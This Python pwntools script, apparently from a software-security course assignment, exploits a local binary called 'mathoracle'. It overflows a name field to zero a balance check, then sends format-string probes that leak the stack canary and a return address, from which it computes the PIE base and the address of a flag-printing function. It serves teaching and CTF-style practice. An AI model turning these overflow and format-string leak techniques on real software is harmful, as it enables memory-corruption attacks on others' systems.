#!/usr/bin/env python3
"""Task 1 - find the format-string slots that leak the canary and the return address.

Run it from the task directory so that ./mathoracle resolves:

    cd Software_Security_2/assignment/task1_secureAI_mathoracle
    python3 ../../bug_hunt/scripts/task1_probe_fmt.py

Background: read(0, user.name, 0x20) writes 32 bytes into a 16-byte field, so the
last four of those bytes land in user.balance (name + 16).  Setting them to 0
unlocks feedback(), which does printf(fb) on attacker input.
"""
import sys

from pwn import context, process, p32

context.log_level = "error"

FIRST, LAST = 60, 72          # %N$p slots to probe
CANARY_SLOT = 65              # chat_rbp-0x8
RET_SLOT = 67                 # chat_rbp+8  (main+0x4e)
RET_OFFSET = 0x15B5           # main+0x4e - instruction after `call chat`
FERMAT_OFFSET = 0x1249        # target function that prints the flag


def main() -> int:
    try:
        open("./mathoracle", "rb").close()
    except OSError:
        print("[-] ./mathoracle not found - run me from assignment/task1_secureAI_mathoracle")
        return 1

    p = process("./mathoracle")

    # Stage 1: 16 filler bytes fill name[], the next 4 set balance = 0.
    p.recvuntil(b"Your name: ")
    p.send(b"A" * 16 + p32(0))

    # Stage 2: feedback() read()s BEFORE printing its prompt, so send the probe now.
    p.recvuntil(b"you can only leave feedback.\n")
    p.sendline(b".".join(b"%%%d$p" % i for i in range(FIRST, LAST)))

    p.recvuntil(b"Your feedback: ")
    words = p.recvline().strip().split(b".")
    p.close()

    print(f"{'slot':>6}  {'value':>20}")
    for i, w in zip(range(FIRST, LAST), words):
        print(f"%{i:>3}$p  {w.decode():>20}")

    leak = {}
    for i, w in zip(range(FIRST, LAST), words):
        try:
            leak[i] = int(w, 16)
        except ValueError:
            leak[i] = None

    print()
    # %65$p and %67$p are fixed stack slots of chat()'s frame on this binary.
    canary = leak.get(CANARY_SLOT)
    code = leak.get(RET_SLOT)

    if code:
        base = code - RET_OFFSET
        print(f"[+] leaked return address : {code:#018x}  (main+0x4e)")
        print(f"[+] PIE base              : {base:#018x}")
        print(f"[+] fermat()              : {base + FERMAT_OFFSET:#018x}")
    else:
        print(f"[-] %{RET_SLOT}$p was not a hex value - rerun, or widen the slot range")
    if canary:
        print(f"[+] stack canary          : {canary:#018x}")
    else:
        print(f"[-] %{CANARY_SLOT}$p was not a hex value - rerun")
    print(f"[*] slots used: canary %{CANARY_SLOT}$p, return address %{RET_SLOT}$p")
    return 0


if __name__ == "__main__":
    sys.exit(main())
